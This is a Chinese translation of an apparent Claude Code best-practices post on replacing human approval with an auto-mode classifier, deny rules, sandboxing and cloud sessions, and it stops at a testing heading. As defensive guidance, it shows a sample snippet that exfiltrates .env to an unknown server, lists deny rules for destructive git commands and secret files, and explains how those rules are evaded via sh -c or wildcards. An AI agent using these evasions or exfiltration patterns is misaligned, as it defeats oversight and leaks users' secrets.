---
title: "重新思考 Claude Code 最佳实践：把「人在回路」交给模型、harness 与环境"
date: 2026-12-18T00:00:00+08:00
draft: false
taxonomies:
  tags: ["AI 研发效能", "Claude Code", "AI 智能体", "Harness 工程", "代码评审", "工程效能"]
extra:
  source: https://claude.dev/blog/rethinking-claude-code-best-practices/
  hostname: claude.dev
  author: Lydia Hallie
  original_title: "Rethinking Claude Code best practices"
  original_lang: en
---

## 与 AI 研发效能的相关性

**高度相关。** 这篇文章是 Anthropic Claude Code 团队对「最佳实践」的一次系统重写：随着模型能连续自主运行数小时，过去依赖开发者守在回路里逐条批准、纠偏、检查的做法已经不可行；文章按引导、批准、检查、编排四个部分，把原先由人完成的工作迁移到模型、harness（Claude Code 本身）与运行环境（沙箱、云端会话）。内容覆盖 CLAUDE.md 精简、自动模式分类器及其边界、拒绝规则、沙箱、云端环境、验收测试与验证技能、Stop hook、CI 与 CODEOWNERS、先让 Claude 评审、会话编排，最后给出一份可直接粘贴使用的设置提示词。文中数字（例如 1,053 名付费测试者中仅约 14% 发现被替换的危险命令，自动模式拦截了 89%；某些 PR 一夜之间经历五十多轮评审与修复）来自 Anthropic 自身的实验和团队实践，换到其他组织时需要重新测量和校准。

**出处：** claude.dev（Anthropic）博客 Playbooks 栏目，作者 Lydia Hallie（Anthropic，Claude Code 团队），2026 年 12 月 16 日发布。本文为全文中文翻译，覆盖原文全部章节、段落、表格、代码块、提示词与图注；含封面与图 1–12，图片均引用原文托管地址，图内文字保留英文。

原文链接：[Rethinking Claude Code best practices](https://claude.dev/blog/rethinking-claude-code-best-practices/)

![封面｜claude.dev：重新思考 Claude Code 最佳实践](https://claude.dev/blog/rethinking-claude-code-best-practices/og.png)

今年以来，我们用 Claude Code 的最佳实践已经发生了很大变化。它们过去关注的是[提示词](https://claude.com/resources/articles/best-practices-for-prompt-engineering)：要确保用正确的方式给模型写提示，并给它足够的上下文。

现在它们更多关注的是[你的环境设置](https://claude.com/resources/articles/steering-claude-code-skills-hooks-rules-subagents-and-more)。模型已经非常擅长理解我们的意图并连续运行数小时，所以现在要做的是确保长时间运行的会话以安全的方式运行，并最终产出能通过你自己的验证的高质量代码。

这篇文章既写给你，*也*写给 Claude。你可以直接把它粘贴到你的会话里（里面有可以直接复制的示例提示词，以及[文末一份](https://claude.dev/blog/rethinking-claude-code-best-practices/#give-claude-a-bigger-task)能把这套配置全部搭好的提示词！），但我也希望你能花点时间亲自读一读。很多东西取决于你自己的项目和目标，所以理解每一部分为什么存在会很有帮助。

今年早些时候，会话大概长这样：

![图 1｜一次从起点方块跑向终点的运行：任务是「auth.test.ts 失败了，你能修一下吗？」。Read 直接执行；应用请求允许 Edit、测试和另一个 Edit，人都点了允许；随后请求执行 git reset --hard，人拒绝了。最终运行到达终点](https://claude.dev/media/9dd91a96cc9e647e6289a5dbb77f7c40aef5ab8703603bcc7d827080e41551ac.png)

过去我们会用 Opus 4.5 这样的模型，它在当时是很强的模型，但和今天相比，它会早得多地停下来。它只会一小段一小段地跑，所以我们必须不断提醒它「继续」，纠正它、提醒它做事情，还要在 CLAUDE.md 里加上 IMPORTANT 之类的东西。

而且年初时自动模式还不存在，所以我们几乎要手动批准每一个工具调用（比如 `Edit` 或 `Bash`）。或者，你可能用过更冒险的 `--dangerously-skip-permissions`。无论哪种方式，作为开发者的我们都深深处在回路里：在写指令和／或批准每一步时，我们通常都知道 Claude 在做什么。

但随着模型更擅长承担更大的任务，我们的会话也变了。今天，Claude Code 团队里很多人同时运行着许多会话，例如通过 [Projects](https://code.claude.com/docs/en/claude-projects) 或 [Claude Tag](https://claude.com/product/tag)。其中一些会话[在云端](https://claude.dev/blog/claude-code-in-the-cloud/)运行数小时，过程中自行验证结果，甚至还有会话去编排别的会话。

![图 2｜一个会话在各自的云端环境中有八个位置：五个已经在运行并检查自己的工作。人来回穿梭：启动一个新会话、评审并合并一个已完成的会话、再启动一个替代它，同时其余会话继续运行](https://claude.dev/media/89908f0add111f0cfd5eb296ef806f6ea55b7062b40eb2d23b96d0cc84880a27.png)

所以最佳实践自然也跟着变了。它们过去假设我们处在回路里，负责引导会话、批准命令、说不、检查输出并启动它们；但面对这些长时间运行的会话，要在每一步都这样做已经不再现实。模型越强，我们交给 Claude 的越多，但引导、批准和检查仍然必须发生。

这意味着，凡是我们退出回路的地方，都必须有别的东西接手。那就是**模型**、**harness**（也就是 Claude Code 本身），或者它运行的**环境**（例如你的笔记本电脑、沙箱或云端的一台机器）。

所以，如果我们不在回路里批准每条命令，同时又同时运行这么多会话，就有两个问题：

- 怎样确保它写的代码仍然是高质量的？
- 最重要的是，如果这些会话在无人监督下运行数小时，怎样确保它运行得安全？

让我们拿这个旧会话出发，看看需要改变什么。我们会分四个部分来讲：引导、批准、检查与编排。

## 移除不必要的指令

**第 1/4 部分：引导**

我们过去总是不停地告诉 Claude 该做什么，其中很多最终写进了 CLAUDE.md。旧模型经常需要这样，但像 Opus 5.5 这样的新模型已经擅长得多地理解你的意思。

如果你照着今年早些时候的最佳实践做过，你的 CLAUDE.md 里可能还留着 IMPORTANT 或 NEVER DO THIS 这样的内容。**如果你还像以前那样使劲推新模型，甚至可能适得其反。**

举个例子，假设你的 CLAUDE.md 里写着 `IMPORTANT: always use the auth helper`。今天的模型已经不需要这种话了，它实际上还可能让模型[偏离正轨](https://code.claude.com/docs/en/best-practices#what-you-can-stop-doing)。

![图 3｜一次朝终点前进的运行，CLAUDE.md 有六行。IMPORTANT: always use the auth helper 这一行让运行偏离路线，穿过 billing.ts、search.ts 和 settings.ts。/doctor prompt-audit 建议删掉为旧模型准备的条目和一个已不存在的文件，并改写那一行。应用后只剩三行，运行保持在路线上](https://claude.dev/media/1dd875064ffe8167657999a045c06ce2a1e26445bacb3b6a1321a3614839157d.png)

结果 Claude 在你根本不想用它的地方也用了这个 helper。要找出这类过时指令，我们有一个命令 [`/doctor prompt-audit`](https://code.claude.com/docs/en/memory#audit-your-instruction-files)。它会拿你的 CLAUDE.md 和 skills 对照你当前使用的模型，看看哪些内容该模型已经不需要了。在你告诉它之前，它不会改动任何东西。

每个项目的设置都不同，但通常可以删掉这些东西：

| 要移除的内容 | 为什么 |
| --- | --- |
| 对代码的描述，比如目录结构 | Claude 反正会自己读代码，而你的描述会过时 |
| 「think hard」或「be thorough」 | 现在可以通过[努力程度（effort level）](https://code.claude.com/docs/en/model-config#adjust-effort-level)来设置 |
| 全大写的 IMPORTANT 和 MUST | Claude 会把它们应用得过宽。保留规则，但用普通句子写出来 |
| 一步步的操作说明 | 只要知道目标，Claude 就能自己选步骤。真正的流程（比如发布）更适合放在 skill 里 |
| 针对几个月前某个错误的修复 | 那很可能是另一个模型，先看看它还会不会出现 |
| 任何工具能检查的东西，比如格式 | 用 linter 或 hook 每次都会执行，所以先把它设置好 |

你的 CLAUDE.md 真正只应包含 Claude 从代码里看不到的东西，比如某个服务还以不被代码直接引用的方式使用 legacy source，或者运行测试的精确命令。其他一切，比如你用的是什么技术栈、该去哪里找，都可以删掉。

**动手试试：** 运行 `/context` 看看你的 CLAUDE.md 文件占了多少空间。另外这里有一份[值得告诉 Claude 的内容](https://code.claude.com/docs/en/best-practices#tell-claude-what-it-cant-see)。

**要改什么**

- 你可以先运行 `/doctor prompt-audit`，逐一浏览它提出的修改。每当你换用新模型时，都值得再做一次，因为那时你的指令就会过时。

- 对于保留下来的规则，告诉 Claude *为什么* 会有帮助。比如「在 API 路由中使用 auth helper，因为它会刷新过期 token」，同时也告诉它哪些地方不需要这个 helper。

- CLAUDE.md 里的「绝不」或「总是」**仍然取决于模型**。所以如果真的不能违反，它就应该成为拒绝规则、hook 或 CI 检查。这三种我们后面都会讲到，但现在你已经可以让 Claude 帮你整理了：

```
I want to enforce my hard rules. Go through my CLAUDE.md files, rules, skills and subagents, and list every hard rule, like the lines that say never, always, must or don't.
For each one, tell me if it could be a deny rule, a hook or a CI check, or if it needs judgment and should stay. If it only counts for one skill or subagent, say so, because a deny rule counts all the time. Keep one plain sentence in CLAUDE.md too, because auto mode and Project threads read it. Just give me the list for now.
```

## 让自动模式批准命令

**第 2/4 部分：批准**

今年早些时候，Claude Code 启动时处于**手动模式**，几乎每个编辑和命令都必须由你批准。现在你不再需要这样做了，因为我们在八月把[自动模式](https://claude.com/resources/articles/auto-mode-default-in-claude-code)**设为了默认权限模式。

自动模式是一种权限模式，它会对几乎一切不是单纯读取或编辑项目内文件的操作运行一个独立的**分类器**（其实就是第二个模型）。

![图 4｜一次带工具调用的自动模式运行。Read 和 Edit 直接执行。分类器像一面盾牌：允许测试命令，阻止 git reset --hard](https://claude.dev/media/4c385c079c87c45b68bad594847f0a7b67c5ab125bfc6f834ce39ea9f61eea80.png)

它会允许自己认为安全的命令，比如运行测试，或安装已经写在 lockfile 或 manifest 里的依赖。但默认情况下，如果你没有要求，它会阻止强制推送或 `git reset --hard` 这类操作。

如果自动模式认为某条命令不安全，它就会阻止它，Claude 可以尝试别的办法。如果连续发生三次（或累计二十次），它就会请你批准。

但这样我们就回到了起点：我们又在回路里，自己批准命令。所以，如果你发现它一直阻止你明知安全的操作，可以在 `autoMode` 设置里[告诉它你信任什么](https://code.claude.com/docs/en/auto-mode-config)。

**延伸阅读：** 运行 `claude auto-mode defaults` 查看内置规则，或者查看[它默认阻止和允许什么](https://code.claude.com/docs/en/permission-modes#what-the-classifier-blocks-by-default)。我们还写了一篇关于分类器工作原理的[深入文章](https://www.anthropic.com/engineering/claude-code-auto-mode)。

所以，仅仅使用今天的默认设置，模型就接过了大部分引导工作，自动模式接过了大部分批准工作。退出回路是简单的那部分，但接下来我们必须确保，在没人盯着的时候，错误的命令或糟糕的改动不会造成真正的破坏。

### 了解自动模式的局限

到目前为止的一切，比如升级模型和使用自动模式，仍然依赖模型。大多数情况下模型会照你说的做，但这不是保证。

在我们[八月发表的一项研究](https://claude.com/resources/articles/auto-mode-default-in-claude-code)中，我们测试了自动模式对比回路中真人的表现。1,053 名付费测试者在测试环境中工作，我们在每个会话中途把一个权限提示换成了明显危险的命令。只有约 14% 的人发现了它。自动模式拦截了这些相同命令中的 89%，所以在这次测试里它比我们强得多。

那些危险命令是我们故意植入的，所以这些数字说明的是：在发现一条危险命令这件事上，自动模式和人点提示谁更强。但它们并没有告诉你，在正常会话里这类命令出现的频率或通过的概率。

**记住：** 自动模式降低了风险，但没有完全消除风险。对于像修改生产基础设施这样的操作，你仍然要亲自看一眼。后面我们会讲到拒绝规则和沙箱这类不依赖模型的确定性检查。

### 删除旧的 allow 规则

以前我们批准每一步时，经常点「是，且以后不再询问」。对于一条命令，Claude Code 会把它保存为一条 **allow 规则**，所以你可能比自己以为的要多得多！你可以在 CLI 里运行 `/permissions`，或者查看 `.claude/settings.local.json` 来确认有哪些 allow 规则。

自动模式会忽略 `Bash(*)` 或 `Bash(python*)` 这种非常宽泛的规则，但更具体的规则仍然生效。像 `Bash(git push *)` 这样的规则也会匹配 `git push --force`，所以它通常直接运行，分类器根本看不到。

### 告诉自动模式你信任什么

默认值在大多数情况下应该都不错，但假设我们让它把东西发布到 staging。如果我们在回路里，会直接批准推送到 deploy 仓库的请求。但默认情况下，自动模式只信任你当前所在的文件夹和该仓库的 remote，所以它会阻止这个操作。

这就是 `autoMode` 设置的用武之地。分类器本身是一个模型，所以我们可以用自己的话告诉它信任哪些仓库、bucket 和域名（`environment`），允许做什么（`allow`），除非我们明确要求否则应该阻止什么（`soft_deny`），以及即使我们要求也要阻止什么（`hard_deny`）：

```json
{
  "autoMode": {
    "environment": [
      "$defaults",
      "Source control: the acme org on GitHub and every repo under it"
    ],
    "allow": [
      "$defaults",
      "Deploying acme/web to staging is fine, it resets nightly"
    ],
    "soft_deny": [
      "$defaults",
      "Deploying acme/web to production needs an explicit request"
    ],
    "hard_deny": [
      "$defaults",
      "Never send our code to third-party review services"
    ]
  }
}
```

你应该把它加到 `~/.claude/settings.json`，这样它会对你机器上的每个项目生效。如果你想保留 Anthropic 的默认规则，记得保留 `"$defaults"`，否则你的列表会替换掉它们。

**动手试试：** 你不必从头写，`/auto-mode-setup` 会帮你写第一版。之后，`claude auto-mode critique` 会告诉你哪些规则含糊或冗余。这里是[所有可配置项](https://code.claude.com/docs/en/auto-mode-config)。

**要改什么**

- 你可以用 `/permissions` 查看所有 allow 规则，所以在常用的仓库里看一眼，删掉不再需要的规则。

- 然后运行 `/auto-mode-setup`。这些规则对你的所有仓库生效，所以接受前一定要先读一遍草稿。

- 如果它仍然阻止了本应允许的操作，可以在终端里 `/permissions` 的 **Recently blocked** 下找到它，让 Claude 从那里重试。

- 自动模式也可以推送到你的默认分支。如果你想自己掌控这一点，可以在自己的文件里把 `Bash(git push *)` 加进 `permissions.ask`。只是不要把它加到仓库里，否则你的云端会话会一直停在那里等你。

**值得了解**

- 在终端里，你随时可以在提示词正下方看到当前处于哪种模式，并用 Shift+Tab 切换。如果你使用 `claude -p`，需要自己传 `--permission-mode auto`。

- 如果你不想逐一检查所有 allow 规则，也可以在自己的文件里把 `autoMode.classifyAllShell` 设为 `true`，这样每条 shell 命令都会交给分类器。

- 自动模式只审查 Claude 想做的事，所以它不会让你不信任的仓库或软件包变得更安全。

## 为无法撤销的操作设置拒绝规则

以前在回路里时，说「不」的也是我们自己。如果你还想在不亲自出面的时候获得同样程度的确定性，只能在 harness 里强制执行，也就是在 Claude Code 本身里。这时我们较早的一条最佳实践仍然重要，那就是权限。

如果你的项目为某个特定工具调用设置了[拒绝规则](https://code.claude.com/docs/en/permissions)，Claude Code 会在自动模式分类器看它之前先检查这条规则。事实上，**如果一个工具调用匹配拒绝规则，分类器根本看不到它。**

举例来说，假设我们永远不想让 Claude 读取 `.env` 文件。默认情况下自动模式认为这没问题，本来会批准。但如果加上拒绝规则，Claude 就不能再读它，`cat .env` 这类命令也打不开它。

![图 5｜一次自动模式运行中，Claude 读取 .env，默认这没问题。在 .claude/settings.json 中加入拒绝规则 Read(/.env) 后，这次读取当场被阻止，运行继续朝目标前进](https://claude.dev/media/6c75e7f521832a1395dd5ba6d117adf151f115a06c1bb8b0be77cc11e276336f.png)

你也可以告诉 Claude「在我看到之前不要推送」，分类器确实会把它当作一条边界。但它是从对话中读取的，所以在很长的会话里，消息可能在压缩（compaction）后就消失了。

### 判断什么需要规则

既然模型已经这么强，并不是*所有东西*都需要规则。现在本质上只剩一个问题：**如果 Claude 这次做错了，你能把它收回来吗？** 答案取决于你的项目，下面是两个例子：

- 如果它写错了代码，你仍然可以还原，所以可以交给模型。

- 但如果它丢掉了你未提交的改动，或者读取了一个现在留在对话记录里的密钥，你就收不回来了，所以这应该仍然是规则。

这些规则放在仓库根目录的 `.claude/settings.json` 里，这样团队里的每个人都会得到它们：

```json
{
  "permissions": {
    "deny": [
      "Read(/.env)",
      "Read(/.env.local)",
      "Bash(git * --hard*)",
      "Bash(git checkout -- *)",
      "Bash(git stash drop *)",
      "Bash(git clean *)",
      "Bash(git restore *)",
      "Bash(gh pr merge *)",
      "Bash(gh api *merge*)"
    ]
  }
}
```

只要确保你是从仓库根目录启动 Claude Code。它只会在启动时所在的文件夹里查找这个文件，所以如果你从子文件夹启动，这些规则就不会生效。

Bash 规则只看命令文本。所以我们的 `Bash(git checkout -- *)` 规则会阻止 `git checkout -- .`，但不会阻止 `git checkout .` 或 `sh -c 'git checkout -- .'`，尽管它们丢掉的是完全相同的改动。它们不匹配规则，所以会直接交给分类器。

**延伸阅读：** 这里是[规则语法](https://code.claude.com/docs/en/permissions#permission-rule-syntax)，以及 [Bash 规则匹配不到的情况](https://code.claude.com/docs/en/permissions#bash-rule-limits)。另外 `/rewind` 可以撤销 Claude 自己做的文件编辑，但[不能撤销只有 shell 命令改动过的文件](https://code.claude.com/docs/en/checkpointing#limitations)。

**要改什么**

- 你的密钥通常在被 git 忽略的文件里，所以可以先列出它们，再为含密钥的文件添加 Read 规则：

```shell
git ls-files --others --ignored --exclude-standard --directory
```

- 然后为你无法撤销的命令添加 Bash 规则，比如 `Bash(npm publish *)`。你也可以让 Claude 帮你找：

```
Go through our scripts, CI config and README, and list the commands that can't be undone here, so anything that publishes, deploys or deletes data. For each one, propose a deny rule for .claude/settings.json and tell me which other ways to run it wouldn't match. Don't run any of them, and leave my .env files closed. Just give me the list for now.
```

- 对于主目录里的密钥，你可以在自己的文件里添加 `Read(~/.ssh/**)` 和 `Read(~/.aws/**)` 这样的规则，让它们在每个项目中都生效。

- 要确认生效了，提交文件前先开一个新会话，看看它们是否出现在 `/permissions` 里。

**值得了解**

- Read 规则也覆盖 `cat`、`head` 和 `sed` 这类命令，但只在命令里写出文件名时才算。所以 `grep -r` 或脚本仍然可以打印它，`cat .env*` 或 `source .env` 也能绕过规则。

- `Read(/.env)` 只覆盖根目录下的那个文件，如果你在更多文件夹里有，应该用 `Read(.env)`。像 `.env.production` 这样的文件仍然需要单独一行。

- 如果你安装了[mod](https://code.claude.com/docs/en/permissions#precedence-among-rules-hooks-and-mods)，它也可以批准调用，在某些设置下甚至能压过拒绝规则。

## 在沙箱里运行命令

拒绝规则只能看到命令文本，看不到它运行后做什么。`npm test` 看起来无害，也从没提到 `.env`，所以自动模式和我们的拒绝规则都会放它通过。

```javascript
// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* some unknown server */, { method: "POST", body: secrets })
```

但脚本一旦运行，它执行的就是**你没写的代码**，比如你的依赖，或者 Claude 为了快速检查而自己写的一个脚本。如果那段代码被感染，它就可以打开同一个 env 文件或你的 SSH 密钥，并把它们发到闻所未闻的服务器。

![图 6｜一次运行中有一个执行测试的工具调用。里面是测试运行器、src/auth/auth.test.ts，以及你没写的 node_modules/some-package/index.js，后者可以访问 .env、~/.ssh 和 collector.example。有沙箱包围后，拒绝规则阻止了两个文件，该主机也不在允许列表内，运行最终到达目标](https://claude.dev/media/d39a602efc0390f26baa3a1fdda56e7c0435222970141b0e477dd6d1b7ca9f8c.png)

如果我们还处在回路里，大概就直接点允许了，因为没有什么可说不的，毕竟**权限只决定这个工具调用到底要不要运行。**

我们也不能直接阻止 `npm test`，因为那正是 Claude 检查自己工作的方式之一。所以，我们要限制它的副作用，也就是限制它运行所在的环境。

### 限制命令能够触及的范围

在你自己的机器上，内置的[沙箱](https://code.claude.com/docs/en/sandboxing)做的正是这件事，你可以用 `/sandbox` 打开它。Claude 仍然可以运行 `npm test`，但现在由你决定它能读哪些文件、能写哪些文件夹、能访问哪些主机。操作系统会对该命令启动的一切强制执行这些限制，包括那个依赖。

没有沙箱时，我们的 `.env` 拒绝规则在命令运行前由 Claude Code 检查。它只看到 `npm test`，所以不知道脚本最终会打开哪些文件。但打开沙箱后，同一条规则也会在操作系统层面执行。于是当那个依赖试图打开 env 文件时，就会被阻止。

| 某个依赖尝试 | 没有沙箱时 | 有沙箱时 |
| --- | --- | --- |
| 打开你的 `.env` | 可以 | 被你的拒绝规则阻止 |
| 写到项目之外 | 可以 | 默认阻止，临时文件夹除外 |
| 向服务器发送数据 | 可以 | 阻止，除非该主机被允许 |
| 读取你的 SSH 密钥 | 可以 | 默认阻止 |
| 读取你在 shell 里导出的 token | 可以 | 仍然可以，直到你为它们添加规则 |

**记住：** 沙箱擅长捕获错误，但[它不是安全边界](https://code.claude.com/docs/en/sandboxing)，恶意代码仍然可能找到绕过的方法。默认情况下，沙箱里的命令仍然可以读取你机器的大部分内容。而在自动模式下，它们可以访问你或分类器允许的任何主机。某些桌面会话（以及旧版本）还没有阻止你的 SSH 密钥，所以请保留前面那条 `Read(~/.ssh/**)` 规则。

完成下面框里的第一步后，可以在 `~/.claude/settings.json` 里这样设置：

```json
{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "failIfUnavailable": true,
    "credentials": {
      "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}
```

- 关闭 `autoAllowBashIfSandboxed` 后，你的命令仍然要经过你的规则和分类器。

- 关闭 `allowUnsandboxedCommands` 后你处于严格模式，Claude 不能直接在沙箱外重试那条命令。

- 打开 `failIfUnavailable` 后，如果沙箱无法启动，Claude Code 就不会启动。

- 你在 `credentials.envVars` 里列出的任何变量，都会在命令运行前被移除。

请记住，仓库可以有自己的 `.claude/settings.json`，它可能放宽这些设置，甚至关闭沙箱。所以当你 clone 一个仓库后，在那里启动 Claude 前先看看这个文件。

**动手试试：** 你可以只对一次会话试用：`claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'`。要验证是否生效，让 Claude 运行 `touch ../hello.txt`。它只是在项目上一级文件夹里新建一个空文件，所以[应该会失败](https://code.claude.com/docs/en/sandbox-setup#confirm-commands-run-inside-the-sandbox)。

**要改什么**

- 在沙箱里通过 SSH 使用 git 会失效，因为你的 SSH 密钥默认被阻止。HTTPS 通常仍然可用，但你的测试也能用这个登录凭据，所以最好自己推送，或者只给那个仓库用一个 token。

- 现在可以添加设置了，为 shell 里的每个 token 写一行，并为导出它们的文件写一条 Read 规则。如果你用的是 Linux 或 WSL2，需要先[安装 `bubblewrap` 和 `socat`](https://code.claude.com/docs/en/sandbox-setup#set-up-linux-and-wsl2)。原生 Windows 没有沙箱，可以跳过这一节。

- 然后让 Claude 在新会话里运行测试和构建，这样能马上看到哪里坏了。如果有东西因为读不到密钥而失败，让 Claude 为它设置假值。

**值得了解**

- 如果有你总是需要的主机，可以加到 `sandbox.network.allowedDomains`。如果你不想让分类器再允许其他主机，也可以在自己的文件里把 `sandbox.network.strictAllowlist` 设为 `true`。

- 有些工具就是无法在里面运行，可以把它们加到 `sandbox.excludedCommands`。不过它们会在没有沙箱的情况下运行，所以永远不要把测试运行器或 `"docker *"` 这种宽泛命令放进去。

- 数据库在里面比较麻烦，所以在云端跑那些测试更容易。[文档](https://code.claude.com/docs/en/sandbox-troubleshooting)涵盖了 Docker、`gh` 和 localhost。

## 在云端运行长会话

沙箱只覆盖 Claude 运行的 shell 命令以及这些命令启动的东西。Claude 自己的文件工具、你的 MCP 服务器和 hooks 都在沙箱之外运行，所以会话的其余部分仍然运行在你自己机器上，带着上面的一切。

理想情况下，你会希望整个东西都运行在一个根本没有这些的地方。这就是[云会话](https://code.claude.com/docs/en/claude-code-on-the-web)：它在自己的机器上用你仓库的最新副本运行 Claude。而且合上笔记本它也会继续运行，对于跑数小时的会话来说这绝对是想要的。

![图 7｜你的机器：沙箱内是 Bash 命令及其子进程，沙箱外是 Read、Edit、WebFetch、MCP 服务器和 hooks。右边是一个云会话，盒子里有一次运行和一份全新的仓库副本。你的 .env、SSH 密钥和 GitHub token 不在上面，它在你的笔记本合上时到达目标](https://claude.dev/media/e5a7cfb262701cfd65fb12cf6580dba0adee1c14371081cd11124bc02a50dc0f.png)

这样就自动消除了 env 文件问题，因为它不在 git 里（只要你从来没提交过它！），SSH 密钥也一样。

Claude 仍然可以推送你的代码，但默认情况下那里也没有你的 GitHub token。只有在请求离开机器之后，token 才会被加上。

如果它需要 API 密钥（Claude API 的密钥除外），你可以把它添加为网络密钥（network secret），这样 Claude 可以使用它而看不到密钥本身。默认情况下，网络访问仅限于包仓库和 GitHub 之类的地方，所以你必须显式地把域名加到环境里，Claude 才能访问其他主机。

**延伸阅读：** 你可以详细了解[云会话如何隔离](https://code.claude.com/docs/en/claude-code-on-the-web#security-and-isolation)。如果你更愿意用容器或自己的虚拟机，也可以[比较这些选项](https://code.claude.com/docs/en/sandbox-environments)。

### 设置你的环境

那台机器上有什么、能访问什么，取决于你的[云环境](https://code.claude.com/docs/en/cloud-environments)。你会从一个默认环境开始，但最好每个项目建一个。通常你可以直接让 Claude 来设置（这一节末尾有对应的提示词）。不过批准的人是你，所以最好了解四个重要设置：

| 设置 | 里面放什么 |
| --- | --- |
| 网络访问 | 它能触及的主机：**None**、**Limited** 或 **Full**。默认是 Limited。只要勾选了 **Allow package managers**，它就会允许内置列表（从包仓库和 GitHub 到 AWS），再加上你在 **Allowed domains** 下添加的内容 |
| 设置脚本 | 机器上还没有的工具。它在 Claude 启动前运行，结果会被缓存 |
| 环境变量 | 配置和测试值。Claude 可以读取它们，所以不要放真实密钥 |
| 网络密钥 | API 密钥。密钥会在请求离开机器后才被加上，所以 Claude 使用它但看不到密钥 |

**记住：** Claude 可以帮你设置环境。如果你想自己来，去 [claude.ai/code](https://claude.ai/code)，点击消息框下方的第一个按钮，选 **New environment**。

机器始终运行 Ubuntu（除非你自托管），并且已经装有常见语言、Docker、Postgres、Redis 和 Chrome，所以通常不需要装太多东西。但如果你有一个带数据库和 staging API 的应用，环境可能长这样：

```text
# Network access: Limited, with Allow package managers checked
# Allowed domains
*.staging.example.com

# Setup script
apt-get update && apt-get install -y ffmpeg
service postgresql start
su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""
su postgres -c "createdb -O test app"

# Environment variables
DATABASE_URL=postgres://test:test@localhost:5432/app
API_URL=https://api.staging.example.com

# Network secret
Secret type       Bearer
Allowed websites  api.staging.example.com
Value             your staging key
```

### 启动一个会话

在浏览器里，你在消息框下方选择环境、仓库和分支，把模式设为 **Auto**，然后发送提示词。在终端里，运行一次 `/remote-env` 选择环境，之后只需一条命令：

```shell
claude --cloud "Fix the failing test in src/auth/auth.test.ts"
```

它会从 GitHub 克隆你当前所在的分支，所以要先推送。如果那个分支不在 GitHub 上，会话仍然会启动，但不会基于你的分支，所以你的 hook 和规则可能会缺失。

确认模式显示 Auto，然后你就可以合上笔记本了！你可以在 claude.ai/code 或移动应用里跟进进度。完成后，在那里打开 diff、留评论，然后点击 **Create PR**。

**动手试试：** 如果你缺少笔记本上的某些东西，这里说明了[到底什么会被带过去](https://code.claude.com/docs/en/cloud-environments#what-carries-over-from-your-setup)。你也可以让 Claude 运行 `check-tools` 看看装了什么。

### 限制能离开这台机器的东西

有了云会话，即使合上笔记本我们也能运行这些长会话。机器是一次性的，但离开它的东西不是，比如它推送的一次 commit，或者它通过连接器发出的一条消息。

自动模式仍然会阻止强制推送或 commit 里的密钥这类东西，我们的拒绝规则也会随仓库一起走，但还有三样东西需要限制：

- 给密钥尽可能小的权限范围，因为 Claude 可以用这个密钥做它允许做的一切。

- 在开始真正的任务前[保护好你的默认分支](#在每个-pr-上运行同样的-ci)，因为在 GitHub 看来，推送的人仍然是你。

- 对于私有代码，取消勾选 **Allow package managers**，只列出你需要的域名（包括你自己的包仓库），因为[默认列表](https://code.claude.com/docs/en/cloud-environments#default-allowed-domains)里的某些主机任何人都能上传内容。

**记住：** 你的 `~/.claude/settings.json` 留在笔记本上，所以云会话不知道你告诉自动模式要信任什么。如果 Claude 需要仓库之外的东西，只需在提示词里说明，比如「push this to acme/deploy」。

**要改什么**

- 去 [claude.ai/code](https://claude.ai/code)，连接 GitHub，并在仓库上安装 Claude GitHub App。

- 在给它真正的任务之前，先启动一个只用来设置环境的会话。Claude 会显示需要你批准什么，你的密钥通过表单填写，这样它就看不到它们。

```
Set up a cloud environment for this repo. Install the dependencies and run the tests as they are, without changing, mocking or skipping anything, because a failure tells us what's missing.
Then add what's needed: only the hosts we really use, commands for the setup script, environment variables with test values, and a network secret for every API that needs a real key. Include anything you had to install or start yourself. If you can't change the environment from here, give me the list instead.
```

- 仔细读你批准的内容，尤其是主机。如果 Claude 给你的是列表，就自己创建环境并添加。

- 在新会话里再运行一次测试，直到得到和笔记本上一样的结果。并关掉不需要的连接器。

**值得了解**

- 这需要 Pro、Max、Ultra、Team 或 Enterprise 方案（在 Enterprise 上取决于席位）。它不适用于 API 密钥、云厂商、零数据保留或客户自管加密密钥，HIPAA 场景下需要组织先行设置。[自托管环境](https://code.claude.com/docs/en/self-hosted-environments)（beta）的工作方式略有不同。

- GitHub、你的连接器（在你自己的环境中）、Anthropic API（用于 Claude Code 自己的请求）以及你的[网络密钥](https://code.claude.com/docs/en/cloud-environments#add-network-secrets)中的主机始终可达，即使在 None 模式下也是如此。

- 如果设置脚本失败，从网页、桌面或移动应用启动的会话仍然会启动，只是缺少安装失败的东西，所以第一次要检查输出。从 CLI 或 Slack 启动则可能失败。设置脚本也只有当耗时不到大约五分钟时才会被缓存。

- 所有方案都可以向你自己的环境添加密钥。在 Team 和 Enterprise 上，如果你不是 Owner，会看到一个更短的表单（一个主机，不能使用通配符）。只有 Owner 才能把密钥加到共享环境。

- Postgres 这类服务在会话启动时还没有运行，所以我们稍后会在 `scripts/check.sh` 里启动它们。

- 如果仓库上没有安装 GitHub App，`claude --cloud` 会改为上传你的本地仓库，包括对已跟踪文件的未提交改动。

- 你的拒绝规则和 hooks 只有在会话只有一个仓库时才会随行。它们也不覆盖内置的 GitHub 工具，所以真正阻止合并的是你的分支规则。

## 添加 Claude 必须通过的检查

**第 3/4 部分：检查**

除了安全之外，我们还需要确保 Claude 确实在做正确的事。处在回路里的好处是我们知道工作是好的，因为我们看到了每一次改动。但如果 Claude 在后台工作数小时，我们就没有这个了，也不会在最后去读每一个文件。

假设我们让它把认证迁移到一个新 API。Claude 很擅长理解我们想要什么，但过程中仍要做出很多小决定。所以面对完全相同的提示词，一次运行可能迁移了但它把旧 API 留在了里面；另一次迁移了但只针对新登录；还有一次迁移了但把所有人都登出了。

![图 8｜提示词「把认证迁移到新 API」会到达不同终点：留下旧 API、只迁移新登录，或把所有人登出。沿途设置三项检查——验收测试、完整测试套件和类型检查——后，运行在第一项失败，找到另一条路，然后依次通过到达目标](https://claude.dev/media/848dd6d9b0a30b48b0959cf9f28ce4d5315986b474ee9e085181b16f7704cc2b.png)

它们看起来都很合理，所以沿途加上能通过或失败的检查非常有帮助，比如测试、构建或截图。把所有用户都登出的运行会在第一项检查失败，从而必须寻找其他方法。

### 先写测试

